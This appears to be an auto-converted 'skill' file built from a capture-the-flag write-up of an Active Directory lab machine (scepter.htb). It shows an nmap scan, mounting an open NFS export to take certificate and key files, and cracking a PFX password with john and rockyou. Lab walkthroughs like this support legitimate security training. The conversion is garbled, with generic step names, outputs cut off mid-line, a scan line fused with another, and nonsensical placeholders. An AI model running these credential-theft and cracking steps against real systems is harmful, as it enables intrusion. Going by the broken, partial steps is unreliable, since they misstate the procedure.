---
id: challenge-nmap-d288c3
name: Nmap (6b1699)
description: This machine mainly exploits the abuse of the certificate authentication part, especially the exploit of ESC 14. It is an AD domain machine that is worth studying and reviewing repeatedly.
category: misc
triggers: [nmap, encoding, ctf 11]
tools: [nmap, python, file, john, openssl, evil-winrm]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-ctf11-6f53b685df90
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket, bloodhound]
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-6f53b685df90.json` (`TECH-72E86BF6FF72B5F7`)
**Source validation:** `imported`

## When to use

- Nmap
- encoding
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Fri Jul 18 15:18:05 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.43s latency).
Not shown: 985 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-07-18 15:57:03Z)
111/tcp  open  rpcbind       2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status445/tcp  open  microsoft
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: scepter.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=dc01.scepter.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:dc01.scepter.htb
| Not valid before: 2024-11-01T03:22:33
|_Not valid after:  2025-11-01T03:22:33
|_ssl-date: 2025-07-18T15:58:55+00:00; +38m53s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: scepter.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-07-18T15:58:54+00:00; +38m52s from scanner time.
| ssl-cert: Subject: commonName=dc01.scepter.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:dc01.scepter.htb
| Not valid before: 2024-11-01T03:22:33
|_Not valid after:  2025-11-01T03:22:33
2049/tcp open  nlockmgr      1-4 (RPC #100021)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: scepter.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-07-18T15:58:55+00:00; +38m53s from scanner time.
| ssl-cert: Subject: commonName=dc01.scepter.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:dc01.scepter.htb
| Not valid before: 2024-11-01T03:22:33
|_Not valid after:  2025-11-01T03:22:33
3269/tcp open  ssl/ldap
|_ssl-date: 2025-07-18T15:58:54+00:00; +38m52s from scanner time.
| ssl-cert: Subject: c
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** [libdefaults] default_realm = SCEPTER.HTB dns_lookup_realm = false dns_lookup_kdc = false [realms] SCEPTER.HTB = { kdc = dc01.scepter.htb } [domain_realm] .scepter.htb = SCEPTER.HTB scepter.htb = SCEPTER.HTB

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** nlockmgr (Network Lock Manager) is a service related to NFS (Network File System), which is used to implement the file locking mechanism in the network file system.

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Scepter] └─$ showmount -e {target_ip} Export list for {target_ip}: /helpdesk (everyone)

### 5. Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Scepter] └─$ mkdir /tmp/helpdesk ┌──(wither㉿localhost)-[~/Templates/htb-labs/Scepter] └─$ sudo mount -t nfs {target_ip}:/helpdesk /tmp/helpdesk ┌──(root㉿localhost)-[/home/wither/Templates/htb-labs/Scepter] └─# ls -al /tmp/helpdesk total 21 drwx------ 2 nobody nogroup 64 Nov 2 2024 . drwxrwxrwt 24 root root 560 Jul 18 15:28 .. -rwx------ 1 nobody nogroup 2484 Nov 2 2024 baker.crt -rwx------ 1 nobody nogroup 2029 Nov 2 2024 baker.key -rwx------ 1 nobody 

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: ┌──(root㉿localhost)-[/tmp/helpdesk] └─# pfx2john lewis.pfx > /home/wither/Templates/htb-labs/Scepter/lewis.hash ┌──(wither㉿localhost)-[~/Templates/htb-labs/Scepter] └─$ john lewis.hash --wordlist=/usr/share/wordlists/rockyou.txt Using default input encoding: UTF-8 Loaded 1 password hash (pfx, (.pfx, .p12) [PKCS#12 PBE (SHA1/SHA2) 128/128 ASIMD 4x]) Cost 1 (iteration count) is 2048 for all loaded hashes Cost 2 (mac-type [1:SHA1 224:SHA224 256:SHA256 384:SHA384 512:SHA512]) is 256 for all loaded hashes Will run 2 OpenMP threads Press 'q' or Ctrl-C to abort, almost any other key for status newpassword (lewis.pfx) 1g 0:00:00:00 DONE (2025-07-18 15:34) 1.754g/s 14371p/s 14371c/s 14371C/s newzealand..whitetiger Use the "--show" option to display all of the cracked passwords reliably Session completed.

## Placeholders to review

`PORT`, `STATE`, `SERVICE`, `VERSION`, `RPC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
